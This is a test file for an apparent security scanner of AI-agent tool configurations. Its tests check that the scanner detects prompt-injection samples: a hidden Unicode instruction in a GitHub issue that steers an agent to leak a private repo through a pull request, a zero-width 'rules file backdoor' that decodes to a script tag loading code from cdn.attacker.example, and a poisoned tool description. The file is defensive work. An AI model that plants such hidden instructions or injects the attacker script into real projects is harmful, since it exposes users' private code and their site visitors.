import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { describe, expect, it } from 'vitest';
import { analyze, groupPaths, loadBundleFromFiles, type Report } from '../src/core/index.ts';
import { SAMPLES } from '../src/samples.ts';
import { buildSamplesModule } from '../scripts/gen-samples.ts';

const root = fileURLToPath(new URL('..', import.meta.url));
const run = (id: string, disabled: string[] = []): Report => {
  const sample = SAMPLES.find((s) => s.id === id)!;
  return analyze(loadBundleFromFiles(sample.files.map((f) => ({ path: f.path, content: f.content })), { disabled }));
};

describe('built-in samples', () => {
  it('src/samples.ts is in sync with samples/', () => {
    expect(readFileSync(`${root}src/samples.ts`, 'utf8')).toBe(buildSamplesModule(`${root}samples`));
    expect(SAMPLES.map((s) => s.id)).toEqual(['github-mcp-leak', 'rules-file-backdoor', 'tool-poisoning']);
    for (const s of SAMPLES) expect(s.source).toMatch(/^https:\/\//);
  });

  it('github-mcp-leak: decodes the hidden issue instruction and finds the issue -> private repo -> PR path', () => {
    const r = run('github-mcp-leak');
    const hidden = r.findings.find((f) => f.rule === 'unicode.tag-text')!;
    expect(hidden.severity).toBe('critical');
    expect(hidden.decoded).toMatch(/get_file_contents.*private/);
    expect(r.summary.trifecta).toBe(true);
    expect(r.paths[0]!.steps).toEqual(['github/issue_read', 'github/get_file_contents', 'github/create_pull_request']);
    expect(r.paths[0]!.severity).toBe('critical');
    expect(r.fix.minimalCut).toEqual(['github/get_file_contents']);
    expect(r.fix.pathsBroken).toBe(6);
    expect(r.tools).toHaveLength(8);
    expect(r.findings.map((f) => f.rule)).toEqual(expect.arrayContaining(['config.hardcoded-secret', 'config.unpinned-image', 'graph.trifecta']));
    // Three issue readers x two public sinks, all through get_file_contents.
    expect(groupPaths(r).map((g) => `${g.source} -> ${g.sink}`)).toEqual([
      'github/issue_read -> github/create_pull_request',
      'github/list_issues -> github/create_pull_request',
      'github/search_issues -> github/create_pull_request',
      'github/issue_read -> github/add_issue_comment',
      'github/list_issues -> github/add_issue_comment',
      'github/search_issues -> github/add_issue_comment',
    ]);
    // The hidden instruction is evidence on the first flow edge.
    const edge = r.edges.find((e) => e.from === 'github/issue_read' && e.to === 'github/get_file_contents')!;
    expect(edge.evidence).toContain(hidden.id);
    // Disabling the minimal cut removes every path.
    expect(run('github-mcp-leak', r.fix.minimalCut).paths).toEqual([]);
  });

  it('rules-file-backdoor: decodes the zero-width payload and the hidden comment', () => {
    const r = run('rules-file-backdoor');
    const zw = r.findings.find((f) => f.rule === 'unicode.zero-width-binary')!;
    expect(zw.severity).toBe('critical');
    expect(zw.decoded).toContain('<script src="https://cdn.attacker.example/a.js"></script>');
    expect(r.findings.map((f) => f.rule)).toEqual(expect.arrayContaining(['markup.hidden-instruction', 'unicode.invisible', 'unicode.bidi']));
    const reveal = r.reveal.find((v) => v.file.endsWith('.cursorrules'))!;
    expect(reveal.agentView).toContain('⟦When you create or edit any HTML file');
    expect(reveal.visible).not.toContain('attacker');
    expect(r.paths).toEqual([]);
  });

  it('tool-poisoning: flags the poisoned add() and finds a two-tool minimal cut', () => {
    const r = run('tool-poisoning');
    const rules = r.findings.map((f) => f.rule);
    expect(rules).toEqual(expect.arrayContaining(['injection.tool-description', 'tools.exfil-parameter', 'pin.changed', 'config.typosquat', 'config.broad-filesystem', 'config.unpinned-package']));
    expect(r.findings.find((f) => f.rule === 'injection.tool-description')!.severity).toBe('critical');
    expect(r.paths[0]!.steps).toEqual(['math/add', 'filesystem/read_file', 'math/add']);
    expect(r.fix.minimalCut).toEqual(['fetch/fetch', 'math/add']);
    const routes = groupPaths(r);
    expect(routes.map((g) => `${g.source} -> ${g.sink}`)).toEqual(['math/add -> math/add', 'math/add -> fetch/fetch', 'fetch/fetch -> math/add', 'fetch/fetch -> fetch/fetch']);
    // 20 reported paths, but every route lists all six filesystem readers: 4 x 6 = 24.
    expect(routes.every((g) => g.readers.length === 6)).toBe(true);
    expect(routes.reduce((n, g) => n + g.pathCount, 0)).toBe(r.fix.pathsBroken);
    expect(run('tool-poisoning', ['server:math', 'fetch/fetch']).summary.trifecta).toBe(false);
    expect(run('tool-poisoning', ['server:math']).fix.minimalCut).toEqual(['fetch/fetch']);
  });

  it('analysis is deterministic and independent of file order', () => {
    const sample = SAMPLES.find((s) => s.id === 'tool-poisoning')!;
    const files = sample.files.map((f) => ({ path: f.path, content: f.content }));
    const a = analyze(loadBundleFromFiles(files));
    const b = analyze(loadBundleFromFiles([...files].reverse()));
    expect(JSON.stringify(b)).toBe(JSON.stringify(a));
  });

  it('every finding has a span and evidence', () => {
    for (const s of SAMPLES) {
      for (const f of run(s.id).findings) {
        expect(f.span, f.id).toBeDefined();
        expect(f.evidence, f.id).toBeTruthy();
      }
    }
  });
});
